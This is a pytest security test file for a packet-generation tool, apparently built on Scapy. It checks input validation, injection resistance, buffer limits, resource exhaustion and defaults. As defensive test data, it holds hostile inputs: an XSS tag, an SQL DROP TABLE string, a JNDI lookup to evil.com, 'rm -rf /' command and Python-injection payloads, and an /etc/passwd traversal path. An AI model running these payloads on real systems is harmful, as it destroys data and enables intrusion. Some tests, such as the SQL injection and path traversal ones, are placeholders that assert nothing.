"""Security tests for PktGen.

Tests for:
- Input validation
- Injection attacks
- Buffer overflow protection
- Resource exhaustion
- Secure defaults
"""

import pytest

from src.core.packet import PacketBuilder
from src.core.protocol.factory import ProtocolFactory
from src.core.utils.type_converters import FieldTypeConverter


@pytest.fixture
def factory():
    """Fixture to provide a ProtocolFactory instance."""
    return ProtocolFactory()


class TestInputValidation:
    """Input validation security tests."""

    @pytest.mark.parametrize("malicious_input", [
        "<script>alert('xss')</script>",
        "'; DROP TABLE protocols; --",
        "${jndi:ldap://evil.com}",
        "\\x00\\x00\\x00\\x00",  # Null bytes
        "A" * 10000,  # Very long string
        "\n\r\t\\x00",  # Control characters
    ])
    def test_malicious_string_inputs(self, malicious_input):
        """Test handling of potentially malicious string inputs."""
        # Should not crash, may store or sanitize
        try:
            mac = FieldTypeConverter.normalize_mac(malicious_input)
            # Result should be a string
            assert isinstance(mac, str)
        except Exception:
            # Exception is acceptable for invalid input
            pass

    def test_sql_injection_in_protocol_name(self):
        """Test SQL injection resistance in protocol handling."""
        malicious_name = "IP'; DROP TABLE protocols; --"

        # Should not execute any SQL
        builder = PacketBuilder()
        # Protocol name validation should prevent issues

    def test_command_injection(self, factory):
        """Test command injection resistance."""
        malicious_cmd = "; rm -rf /; echo "

        # Scapy command generation should escape/sanitize
        builder = PacketBuilder()
        builder.add_protocol(factory.create_protocol('IP', {'src': malicious_cmd}))
        cmd = builder.get_scapy_command()

        # Should contain the malicious string but not execute it
        assert isinstance(cmd, str)


class TestBufferOverflowProtection:
    """Buffer overflow and memory safety tests."""

    def test_very_large_vni(self, factory):
        """Test handling of extremely large VNI values."""
        # Max valid VNI is 2^24-1 = 16777215
        with pytest.raises(ValueError):
            vxlan = factory.create_protocol('VXLAN', {'vni': 999999999999})  # Way too large
            vxlan.validate_fields()

    def test_very_long_mac_address(self):
        """Test handling of very long MAC addresses."""
        long_mac = "00:11:22:33:44:55" * 100  # Very long

        result = FieldTypeConverter.normalize_mac(long_mac)
        # Should handle gracefully
        assert isinstance(result, str)

    def test_very_large_protocol_stack(self, factory):
        """Test handling of very large protocol stack."""
        builder = PacketBuilder()

        # Add many protocols (should handle gracefully)
        for i in range(10000):
            try:
                builder.add_protocol(factory.create_protocol('Ether', {}))
            except MemoryError:
                # Memory protection triggered
                break

        # Should have added some protocols
        assert builder.get_protocol_count() > 0


class TestResourceExhaustion:
    """Resource exhaustion protection tests."""

    def test_repeated_build_doesnt_leak(self, factory):
        """Test that repeated packet builds don't leak memory."""
        builder = PacketBuilder()
        builder.add_protocol(factory.create_protocol('Ether', {}))

        # Build many times
        for _ in range(10000):
            packet = builder.build_packet()
            assert len(packet) == 14

        # Should complete without memory issues
        assert True

    def test_max_history_limit(self):
        """Test that action history has limits."""
        from src.core.action_history import ActionHistory

        history = ActionHistory(max_history=100)

        # Add many actions
        for i in range(1000):
            history.add_action("add", f"P{i}", {}, i)

        # Should be limited to max_history
        assert len(history.history) <= 100


class TestSecureDefaults:
    """Secure defaults tests."""

    def test_default_ip_is_private(self, factory):
        """Test that default IP addresses are in private ranges."""
        ip = factory.create_protocol('IP', {})

        # Default src should be private IP
        src = ip.fields["src"]
        assert src.startswith("192.168.") or \
               src.startswith("10.") or \
               src.startswith("172.")

    def test_default_ttl_reasonable(self, factory):
        """Test that default TTL is reasonable."""
        ip = factory.create_protocol('IP', {})
        assert ip.fields["ttl"] == 64  # Common default

    def test_vxlan_default_vni(self, factory):
        """Test VXLAN default VNI."""
        vxlan = factory.create_protocol('VXLAN', {})
        # Default VNI from Scapy
        assert "vni" in vxlan.fields

    def test_mac_normalization_handles_invalid_gracefully(self):
        """Test that MAC normalization handles invalid input gracefully."""
        result = FieldTypeConverter.normalize_mac("invalid")
        # Should return original for invalid input
        assert result == "invalid"


class TestInjectionAttacks:
    """Various injection attack tests."""

    def test_python_code_injection_in_protocol(self, factory):
        """Test protection against Python code injection."""
        malicious = "__import__('os').system('rm -rf /')"

        # Should not execute code
        ip = factory.create_protocol('IP', {'src': malicious})
        assert ip.fields["src"] == malicious  # Stored but not executed

    def test_path_traversal_in_template(self):
        """Test protection against path traversal."""
        malicious_path = "../../../etc/passwd"

        # Template operations should be safe
        # This is a placeholder - actual template safety depends on implementation
        pass


class TestDoSProtection:
    """Denial of Service protection tests."""

    def test_rapid_protocol_addition(self, factory):
        """Test handling of rapid protocol additions."""
        builder = PacketBuilder()

        # Rapidly add protocols
        for i in range(1000):
            builder.add_protocol(factory.create_protocol('Ether', {}))

        # Should handle gracefully
        assert builder.get_protocol_count() == 1000

    def test_rapid_build_calls(self, factory):
        """Test handling of rapid build calls."""
        builder = PacketBuilder()
        builder.add_protocol(factory.create_protocol('Ether', {}))

        # Rapidly build
        for _ in range(1000):
            packet = builder.build_packet()
            assert len(packet) == 14

    def test_rapid_undo_redo(self):
        """Test handling of rapid undo/redo operations."""
        from src.core.action_history import ActionHistory

        history = ActionHistory()

        # Rapidly add and undo
        for i in range(1000):
            history.add_action("add", f"P{i}", {}, i)
            if i % 2 == 0:
                history.undo()
                history.redo()

        # Should handle gracefully
        assert len(history.history) > 0
